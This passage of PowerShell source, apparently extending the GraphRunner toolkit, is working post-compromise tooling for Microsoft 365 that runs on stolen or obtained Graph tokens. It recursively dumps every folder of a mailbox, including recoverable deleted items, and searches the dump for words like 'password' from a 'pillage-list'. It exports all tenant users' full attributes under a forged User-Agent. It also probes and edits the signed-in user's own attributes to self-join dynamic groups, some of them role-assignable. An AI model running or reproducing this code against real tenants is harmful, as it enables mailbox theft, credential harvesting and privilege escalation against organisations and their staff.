            401 { "token invalid or expired — re-authenticate" }
            403 { "access denied — insufficient mailbox rights" }
            404 { "not found — folder/mailbox does not exist" }
            429 { "throttled — retry in a few seconds" }
            500 { "server-side error" }
            503 { "service unavailable — throttled or offline" }
            default { "HTTP $StatusCode" }
        }
    }

    function Test-TokenRefresh {
        if ((Get-Date) - $startTime -ge $refresh_Interval) {
            Write-Host -ForegroundColor Yellow "[*] Pausing script for token refresh..."
            $reftokens = Invoke-RefreshGraphTokens -RefreshToken $refreshToken -AutoRefresh -tenantid $global:tenantid -Resource $Resource -Client $Client -ClientID $ClientID -Browser $Browser -Device $Device
            $headers.Authorization = "Bearer $($reftokens.access_token)"
            Set-Variable -Name refreshToken -Value ([string]$reftokens.refresh_token) -Scope 1
            Set-Variable -Name startTime -Value (Get-Date) -Scope 1
            Write-Host -ForegroundColor Yellow "[*] Resuming script..."
        }
    }

    # dump one folder's messages, then recurse into its childFolders.
    # returns an array of message rows (scoping-safe: no parent-variable mutation)
    function Dump-Folder {
        param([string]$FolderId, [string]$FolderName)
        Test-TokenRefresh
        Write-Host "  [dump] $FolderName"
        $folderRows = @()
        $uri = "https://graph.microsoft.com/v1.0/users/$Mailbox/mailFolders/$FolderId/messages?`$top=$Top&`$select=subject,sender,receivedDateTime,bodyPreview,body"
        try {
            $request = Invoke-RestMethod -Method Get -Uri $uri -Headers $headers
        } catch {
            $code = if ($_.Exception.Message -match 'success: (\d+)') { [int]$Matches[1] } else { 0 }
            Write-Host "  [fail] Could not read folder '$FolderName' (id $FolderId): $(Get-GraphErrorHint $code)"
            return @()
        }
        foreach ($m in $request.value) {
            $folderRows += [PSCustomObject]@{
                Folder         = $FolderName
                Subject        = $m.subject
                Sender         = $m.sender.emailAddress.address
                Receivers      = ($m.toRecipients.emailAddress.address -join '; ')
                Date           = $m.receivedDateTime
                Body           = $m.body.content
                BodyPreview    = $m.bodyPreview
                HasAttachments = $m.hasAttachments
            }
        }
        $next = $request.'@odata.nextLink'
        while ($next) {
            $request = Invoke-RestMethod -Method Get -Uri $next -Headers $headers
            foreach ($m in $request.value) {
                $folderRows += [PSCustomObject]@{
                    Folder         = $FolderName
                    Subject        = $m.subject
                    Sender         = $m.sender.emailAddress.address
                    Receivers      = ($m.toRecipients.emailAddress.address -join '; ')
                    Date           = $m.receivedDateTime
                    Body           = $m.body.content
                    BodyPreview    = $m.bodyPreview
                    HasAttachments = $m.hasAttachments
                }
            }
            $next = $request.'@odata.nextLink'
        }
        # recurse into nested folders (paged)
        try {
            $kids = Invoke-RestMethod -Method Get -Uri "https://graph.microsoft.com/v1.0/users/$Mailbox/mailFolders/$FolderId/childFolders" -Headers $headers
            foreach ($kid in $kids.value) {
                $folderRows += @(Dump-Folder -FolderId $kid.id -FolderName "$FolderName/$($kid.displayName)")
            }
            $nextkids = $kids.'@odata.nextLink'
            while ($nextkids) {
                $kids = Invoke-RestMethod -Method Get -Uri $nextkids -Headers $headers
                foreach ($kid in $kids.value) {
                    $folderRows += @(Dump-Folder -FolderId $kid.id -FolderName "$FolderName/$($kid.displayName)")
                }
                $nextkids = $kids.'@odata.nextLink'
            }
        } catch { }
        return @($folderRows)
    }

    # discover top-level folders (falls back to well-known folder list if discovery fails)
    $topFolders = @()
    try {
        $topFolders = (Invoke-RestMethod -Method Get -Uri "https://graph.microsoft.com/v1.0/users/$Mailbox/mailFolders?`$top=100" -Headers $headers).value
        Write-Host "Discovered $($topFolders.Count) top-level folders in $Mailbox"
    } catch {
        $code = if ($_.Exception.Message -match 'success: (\d+)') { [int]$Matches[1] } else { 0 }
        Write-Warning "Could not enumerate folders for '$Mailbox': $(Get-GraphErrorHint $code) — using well-known folder list"
        $topFolders = @(
            [PSCustomObject]@{ id = "inbox"; displayName = "Inbox" },
            [PSCustomObject]@{ id = "sentitems"; displayName = "Sent Items" },
            [PSCustomObject]@{ id = "deleteditems"; displayName = "Deleted Items" },
            [PSCustomObject]@{ id = "drafts"; displayName = "Drafts" },
            [PSCustomObject]@{ id = "archive"; displayName = "Archive" },
            [PSCustomObject]@{ id = "junkemail"; displayName = "Junk Email" },
            [PSCustomObject]@{ id = "outbox"; displayName = "Outbox" },
            [PSCustomObject]@{ id = "conversationhistory"; displayName = "Conversation History" },
            [PSCustomObject]@{ id = "voicemail"; displayName = "Voice Mail" },
            [PSCustomObject]@{ id = "scheduled"; displayName = "Scheduled" },
            [PSCustomObject]@{ id = "clutter"; displayName = "Clutter" },
            [PSCustomObject]@{ id = "conflicts"; displayName = "Conflicts" },
            [PSCustomObject]@{ id = "msgfolderroot"; displayName = "Top of Information Store" },
            [PSCustomObject]@{ id = "recoverableitemsdeletions"; displayName = "Recoverable Items - Deletions" },
            [PSCustomObject]@{ id = "recoverableitemsversions"; displayName = "Recoverable Items - Versions" },
            [PSCustomObject]@{ id = "recoverableitemspurges"; displayName = "Recoverable Items - Purges" },
            [PSCustomObject]@{ id = "recoverableitemsroot"; displayName = "Recoverable Items - Root" }
        )
    }

    foreach ($folder in $topFolders) {
        if ($folder.PSObject.Properties['totalItemCount'] -and $folder.totalItemCount -eq 0 -and -not $folder.childFolderCount) {
            Write-Host "  [skip] $($folder.displayName) (empty)"
            continue
        }
        $rows += @(Dump-Folder -FolderId $folder.id -FolderName $folder.displayName)
    }

    $rows | Export-Csv $OutFile
    Write-Host "Exported $($rows.Count) plain-text messages from all folders to $OutFile"
}


function Search-CsvMailbox {
    <#
        .SYNOPSIS
            Search the CSV produced by Get-MailboxText for a term across Subject and
            Body — reports EVERY instance with context, highlighted.
            Author: ctrl.cyber
            License: MIT

        .PARAMETER Path

            The CSV produced by Get-MailboxText

        .PARAMETER Word

            Search term (case-insensitive substring match)

        .PARAMETER Context

            Characters of context around each match. Default 20

        .PARAMETER OutFile

            Optional CSV to export hits to

        .EXAMPLE

            C:\PS> Search-CsvMailbox -Path .\mailbox-text.csv -Word "password"

        .EXAMPLE

            C:\PS> Get-Content ./pillage-list.txt | ForEach-Object {
                Write-Host "[*] $_"
                Search-CsvMailbox -Path .\mailbox-text.csv -Word $_ -OutFile ".\hits-$_.csv"
            }
    #>
    param(
        [Parameter(Mandatory)]
        [string]$Path,

        [Parameter(Mandatory)]
        [string]$Word,

        [int]$Context = 20,

        [string]$OutFile = ""
    )

    if ([string]::IsNullOrWhiteSpace($Word)) { Write-Error "Search word required"; return }

    $esc = [char]27
    $resolvedPath = $ExecutionContext.SessionState.Path.GetUnresolvedProviderPathFromPSPath($Path)
    $pattern = [regex]::Escape($Word)
    $highlight = { param($m) "$esc[31;1m$($m.Value)$esc[0m" }

    $rows = Import-Csv -Path $resolvedPath | ForEach-Object {
        $row = $_
        foreach ($field in 'Subject', 'Body') {
            if (-not $row.$field) { continue }
            (($row.$field) -split '\r?\n') | ForEach-Object {
                $line = $_.Trim()
                $pos = 0

                while ($true) {
                    $idx = $line.IndexOf($Word, $pos, [System.StringComparison]::OrdinalIgnoreCase)
                    if ($idx -lt 0) { break }

                    $start = [Math]::Max(0, $idx - $Context)
                    $end = [Math]::Min($line.Length, $idx + $Word.Length + $Context)
                    $snippet = $line.Substring($start, $end - $start)

                    [PSCustomObject]@{
                        Word    = $Word
                        Subject = $row.Subject
                        Folder  = $row.Folder
                        Date    = $row.Date
                        Field   = $field
                        Line    = [regex]::Replace($snippet, $pattern, $highlight, 'IgnoreCase')
                    }

                    $pos = $idx + $Word.Length
                }
            }
        }
    }

    $count = @($rows).Count
    if ($OutFile) {
        $rows | Export-Csv $OutFile
        Write-Host "[*] $count match(es) for '$Word' written to $OutFile"
    }
    elseif ($count) {
        $rows | Format-Table -AutoSize -Wrap
        Write-Host "[*] $count match(es) for '$Word'"
    }
    else {
        Write-Host "[*] No matches for '$Word'"
    }
}


function Get-AzureADUsersFull {
    <#
        .SYNOPSIS
            Dumps every user with the full beta user schema (all attributes), flattens
            array properties for CSV, exports to AzureADUsersFull.csv.
            Author: ctrl.cyber (based on GraphRunner's Get-AzureADUsers)
            License: MIT
            Required Dependencies: GraphRunner.ps1 (Invoke-ForgeUserAgent)

        .PARAMETER Tokens

            Pass the $tokens global variable after authenticating

        .PARAMETER OutFile

            File to output the results to

        .EXAMPLE

            C:\PS> Get-AzureADUsersFull -Tokens $tokens -OutFile AzureADUsersFull.csv
    #>
    param(
        [Parameter(Position = 0, Mandatory = $true)]
        [object[]]
        $Tokens = "",
        [Parameter(Mandatory=$false)]
        [string]$OutFile = "AzureADUsersFull.csv",
        [Parameter(Mandatory=$false)]
        [string]$Resource = "https://graph.microsoft.com/",
        [Parameter(Mandatory=$false)]
        [ValidateSet('Mac','Windows','AndroidMobile','iPhone')]
        [String]$Device = "Windows",
        [Parameter(Mandatory=$false)]
        [ValidateSet('Android','IE','Chrome','Firefox','Edge','Safari')]
        [String]$Browser = "Edge",
        [Parameter(Mandatory=$False)]
        [String]$ClientID = "d3590ed6-52b3-4102-aeff-aad2292ab01c",
        [switch]$GraphRun
    )
    $access_token = $tokens.access_token
    if ($Device) {
        if ($Browser) {
            $UserAgent = Invoke-ForgeUserAgent -Device $Device -Browser $Browser
        }
        else {
            $UserAgent = Invoke-ForgeUserAgent -Device $Device
        }
    }
    else {
        if ($Browser) {
            $UserAgent = Invoke-ForgeUserAgent -Browser $Browser
        }
        else {
            $UserAgent = Invoke-ForgeUserAgent
        }
    }
    if(!$GraphRun){
        Write-Host "[*] Gathering all user attributes from the tenant (beta, full schema)."
    }

    # beta endpoint + select=* returns the full user schema, v1.0 does not support this
    $usersEndpoint = "https://graph.microsoft.com/beta/users?`$select=*"
    $userlist = [System.Collections.Generic.List[object]]::new()
    do{
        try{
            $Headers = @{
                "Authorization" = "Bearer $access_token"
                "User-Agent" = $UserAgent
            }

            $request = Invoke-WebRequest -UseBasicParsing -Method GET -Uri $usersEndpoint -Headers $Headers
        }catch {
            if($_.Exception.Response.StatusCode.value__ -match "429"){
                Write-Host -ForegroundColor red "[*] Being throttled... sleeping 5 seconds"
                Start-Sleep -Seconds 5
                continue
            }
            else{
                Write-Host -ForegroundColor red ("[!] Error: " + $_.Exception.Message)
                break
            }
        }
        $out = $request.Content | ConvertFrom-Json
        $userlist.AddRange($out.value)
        if ($out.'@odata.nextLink') {
            if (!$GraphRun) {
                Write-Host "[*] Gathering more users..."
            }
            $usersEndpoint = $out.'@odata.nextLink'
        }
        else {
            break
        }
    } while ($true)

    if(!$GraphRun){
        Write-Host -ForegroundColor green ("Discovered " + $userlist.count + " users")
    }

    # flatten array-type properties (assignedPlans -> skuId lists, etc.) so Export-Csv
    # doesn't dump "System.Object[]", and build the column set as the UNION of every
    # user's properties so attributes missing on user[0] aren't dropped from the CSV
    $propSet = [System.Collections.Generic.HashSet[string]]::new()
    foreach ($u in $userlist) {
        foreach ($p in $u.PSObject.Properties.Name) { [void]$propSet.Add($p) }
    }
    foreach ($u in $userlist) {
        foreach ($p in @($propSet)) {
            if (-not $u.PSObject.Properties[$p]) { $u | Add-Member -NotePropertyName $p -NotePropertyValue $null }
            if ($u.$p -is [System.Array]) {
                $u.$p = ($u.$p | ForEach-Object { if($_.PSObject.Properties['skuId']){$_.skuId} else {$_} }) -join ';'
            }
            elseif ($u.$p -is [PSCustomObject]) {
                $u.$p = ($u.$p | ConvertTo-Json -Compress)
            }
        }
    }

    $userlist | Export-Csv -Path $OutFile -NoTypeInformation -Encoding UTF8
    if(!$GraphRun){
        Write-Host -ForegroundColor green ("[*] Full attribute data written to " + $OutFile)
    }
}
function Audit-DynamicGroups {
    <#
        .SYNOPSIS
            Audits dynamic groups for rules keyed on self-editable user attributes, and can attempt a self-join.
            Author: <your-name>
            License: MIT
            Required Dependencies: None
            Optional Dependencies: None

        .DESCRIPTION
            Phase 1 (default): enumerates dynamic groups, extracts user.* attributes from each
            membershipRule, probes each attribute for self-editability (write -> readback -> restore),
            and reports which groups could potentially be self-joined.

            Phase 2 (-AttemptJoin): for groups whose rule attributes are writable AND supplied via
            -AttributeValues, sets the values, polls membership until the join is detected or
            -PollMinutes elapses, then restores the original attribute values.

            All attribute changes are reverted. Only the signed-in user's own account is touched.

        .EXAMPLE
            C:\PS> Audit-DynamicGroups -Tokens $tokens
            C:\PS> Audit-DynamicGroups -Tokens $tokens -AttemptJoin -AttributeValues @{ mobilePhone = "+61400000001" } -PollMinutes 15
    #>

    Param(
        [Parameter(Position = 0, Mandatory = $False)]
        [object[]]
        $Tokens = "",

        [Parameter(Mandatory = $False)]
        [switch]$AttemptJoin,

        [Parameter(Mandatory = $False)]
        [hashtable]$AttributeValues = @{},

        [Parameter(Mandatory = $False)]
        [int]$PollMinutes = 10,

        [Parameter(Mandatory = $False)]
        [string[]]$SelfEditableFields = @('businessPhones','mobilePhone','mySite','otherMails','preferredLanguage','usageLocation')
    )

    if($Tokens){
        Write-Host -ForegroundColor yellow "[*] Using the provided access tokens."
    }
    else{
        Write-Host -ForegroundColor yellow "[*] First, you need to login."
        Write-Host -ForegroundColor cyan "[*] Do you want to authenticate now (yes/no)?"
        $answer = Read-Host
        if ($answer.ToLower() -match '^y') {
            Write-Host -ForegroundColor yellow "[*] Running Get-GraphTokens now..."
            $tokens = Get-GraphTokens -ExternalCall
        } else {
            Write-Host -ForegroundColor yellow "[*] Quitting..."
            return
        }
    }

    $headers = @{
        "Authorization" = "Bearer $($tokens.access_token)"
        "Content-Type"  = "application/json"
    }

    function Invoke-Graph {
        param($Method, $Uri, $Body = $null)
        for ($i = 0; $i -lt 3; $i++) {
            try {
                if ($Body) {
                    return Invoke-RestMethod -Uri $Uri -Headers $headers -Method $Method -Body ($Body | ConvertTo-Json -Depth 5)
                }
                return Invoke-RestMethod -Uri $Uri -Headers $headers -Method $Method
            }
            catch {
                if ($_.Exception.Response.StatusCode.value__ -match "429") {
                    $delay = 5 * [Math]::Pow(2, $i)
                    Write-Host -ForegroundColor red "[*] Throttled... sleeping $delay seconds"
                    Start-Sleep -Seconds $delay
                    continue
                }
                if ($i -eq 2) { throw }
                Start-Sleep -Seconds 2
            }
        }
    }

    function Get-GraphErrorDetail {
        param($Exception)
        try {
            $stream = $Exception.Exception.Response.GetResponseStream()
            $reader = New-Object System.IO.StreamReader($stream)
            return ($reader.ReadToEnd() | ConvertFrom-Json).error.message
        }
        catch { return $Exception.Exception.Message.Split("`n")[0].Trim() }
    }

    # ---- Phase 0: gather dynamic groups ----
    $graphApiEndpoint = "https://graph.microsoft.com/v1.0/groups`?`$select=id,displayName,isAssignableToRole,membershipRule,membershipRuleProcessingState"
    $dynamicGroups = @()
    Write-Host -ForegroundColor yellow "[*] Gathering groups and parsing membership rules..."
    do {
        try {
            try { $response = Invoke-Graph -Method Get -Uri $graphApiEndpoint }
            catch {
                if ($_.Exception.Response.StatusCode.value__ -match "429") {
                    Start-Sleep -Seconds 10
                    continue
                }
                throw
            }
            $dynamicGroups += $response.value | Where-Object { $_.membershipRule }
            if ($response.'@odata.nextLink') { $graphApiEndpoint = $response.'@odata.nextLink' } else { $graphApiEndpoint = $null }
        }
        catch {
            Write-Host -ForegroundColor red "Error fetching groups: $_"
            return
        }
    } while ($graphApiEndpoint)

    Write-Host -ForegroundColor Green ("[*] Found " + $dynamicGroups.count + " dynamic groups.")
    if ($dynamicGroups.count -eq 0) { return }

    foreach ($g in $dynamicGroups) {
        $g | Add-Member -NotePropertyName ruleAttrs -NotePropertyValue (
            ([regex]::Matches($g.membershipRule, 'user\.([A-Za-z0-9]+)\b') | ForEach-Object { $_.Groups[1].Value } | Select-Object -Unique)
        ) -Force
    }

    # ---- Phase 1: probe self-editability of every referenced attribute ----
    $allAttrs = $dynamicGroups.ruleAttrs | Sort-Object -Unique
    $originals = @{}
    $writable  = @()
    Write-Host -ForegroundColor yellow ("[*] Probing $($allAttrs.count) unique rule attributes for self-editability...")

    foreach ($attr in $allAttrs) {
        try {
            $me = Invoke-Graph -Method Get -Uri "https://graph.microsoft.com/v1.0/me`?`$select=$attr"
            $orig = $me.($attr)
            $originals[$attr] = $orig

            if ($orig -is [System.Collections.IEnumerable] -and $orig -isnot [string]) {
                $probe = @("audit-probe-$(Get-Random)")
            }
            elseif ($null -ne $orig -and $orig -isnot [bool]) {
                $probe = "1$orig"
            }
            elseif ($orig -is [bool]) {
                $probe = -not $orig
            }
            else {
                $probe = "audit-probe-$(Get-Random)"
            }

            Invoke-Graph -Method Patch -Uri "https://graph.microsoft.com/v1.0/me" -Body @{ "$attr" = $probe }
            Start-Sleep -Seconds 3
            $check = (Invoke-Graph -Method Get -Uri "https://graph.microsoft.com/v1.0/me`?`$select=$attr").($attr)

            if ("$check" -eq "$probe") {
                $writable += $attr
                Write-Host -ForegroundColor Green "[+] $attr is self-editable"
            }
            else {
                Write-Host -ForegroundColor red "[-] $attr is not self-editable (write accepted, value did not persist)"
            }

            $restoreBody = if ($null -eq $orig) { @{ "$attr" = $null } } else { @{ "$attr" = $orig } }
            try { Invoke-Graph -Method Patch -Uri "https://graph.microsoft.com/v1.0/me" -Body $restoreBody } catch {}
        }
        catch {
            $detail = Get-GraphErrorDetail $_
            Write-Host -ForegroundColor red "[-] $attr is not self-editable ($detail)"
            if (-not $originals.ContainsKey($attr)) { $originals[$attr] = $null }
        }
    }

    # ---- UPN integrity check after probing ----
    try {
        $upnNow = (Invoke-Graph -Method Get -Uri "https://graph.microsoft.com/v1.0/me?`$select=userPrincipalName").userPrincipalName
        if ($originals.ContainsKey('userPrincipalName') -and $upnNow -ne $originals['userPrincipalName']) {
            Write-Host -ForegroundColor red "[!] UPN is '$upnNow' but original was '$($originals['userPrincipalName'])' - restoring..."
            Invoke-Graph -Method Patch -Uri "https://graph.microsoft.com/v1.0/me" -Body @{ userPrincipalName = $originals['userPrincipalName'] }
            Write-Host -ForegroundColor Green "[+] UPN restored"
        }
    }
    catch {
        Write-Host -ForegroundColor red "[!] Could not verify UPN integrity: $_"
    }

    # ---- Report ----
    $results = foreach ($g in $dynamicGroups) {
        $joinableAttrs = $g.ruleAttrs | Where-Object { $_ -in $writable }
        [PSCustomObject]@{
            "Group Name"            = $g.displayName
            "Group ID"              = $g.id
            "Is Assignable To Role" = $g.isAssignableToRole
            "Rule State"            = $g.membershipRuleProcessingState
            "Rule Attributes"       = ($g.ruleAttrs -join ', ')
            "Writable Attributes"   = ($joinableAttrs -join ', ')
            "Potentially Joinable"  = ($joinableAttrs.Count -gt 0 -and $g.membershipRuleProcessingState -eq 'On')
            "MembershipRule"        = $g.membershipRule
        }
    }

    $joinable = $results | Where-Object { $_."Potentially Joinable" }
    Write-Host -ForegroundColor Green ("[*] " + $results.count + " dynamic groups audited; " + $joinable.count + " potentially joinable via self-edit.")

    if (-not $AttemptJoin) {
        Write-Host -ForegroundColor yellow "[*] Audit only. Re-run with -AttemptJoin -AttributeValues @{ attr = 'value' } to attempt a live self-join."
        return $results
    }

    # ---- Phase 2: attempt join ----
    $targets = $joinable | Where-Object {
        $attrs = $_."Writable Attributes" -split ', ' | Where-Object { $_ }
        ($attrs | Where-Object { $AttributeValues.ContainsKey($_) }).Count -gt 0
    }
    if ($targets.count -eq 0) {
        Write-Host -ForegroundColor yellow "[*] No joinable groups had writable attributes supplied via -AttributeValues."
        return $results
    }

    foreach ($t in $targets) {
        $attrs = $t."Writable Attributes" -split ', ' | Where-Object { $AttributeValues.ContainsKey($_) }
        foreach ($a in $attrs) {
            Write-Host -ForegroundColor yellow "[*] Setting $a = $($AttributeValues[$a]) to satisfy rule for group '$($t."Group Name")'"
            Invoke-Graph -Method Patch -Uri "https://graph.microsoft.com/v1.0/me" -Body @{ "$a" = $AttributeValues[$a] }
        }
    }

    $targetIds = @($targets | ForEach-Object { $_."Group ID" })
    $deadline  = (Get-Date).AddMinutes($PollMinutes)
    $joined    = @()
    Write-Host -ForegroundColor yellow "[*] Polling membership for up to $PollMinutes minutes..."
    while ((Get-Date) -lt $deadline) {
        Start-Sleep -Seconds 60
        $member = Invoke-Graph -Method Post -Uri "https://graph.microsoft.com/v1.0/me/checkMemberGroups" -Body @{ groupIds = $targetIds }
        $joined = @($member.value)
        if ($joined.count -gt 0) { break }
    }

    if ($joined.count -gt 0) {
        foreach ($gid in $joined) {
            $g = $dynamicGroups | Where-Object id -eq $gid
            Write-Host -ForegroundColor Green "[!] SELF-JOIN CONFIRMED: '$($g.displayName)' ($gid)"
        }
    }
    else {
        Write-Host -ForegroundColor yellow "[*] No membership detected within $PollMinutes minutes (dynamic group processing can lag)."
    }

    # ---- Phase 3: restore everything ----
    foreach ($attr in $originals.Keys) {
        try {
            $restoreBody = if ($null -eq $originals[$attr]) { @{ "$attr" = $null } } else { @{ "$attr" = $originals[$attr] } }
            Invoke-Graph -Method Patch -Uri "https://graph.microsoft.com/v1.0/me" -Body $restoreBody
        }
        catch {
            Write-Host -ForegroundColor red "[!] Failed to restore $attr - restore manually"
        }
    }
    Write-Host -ForegroundColor yellow "[*] Original attribute values restored."

    return $results
}
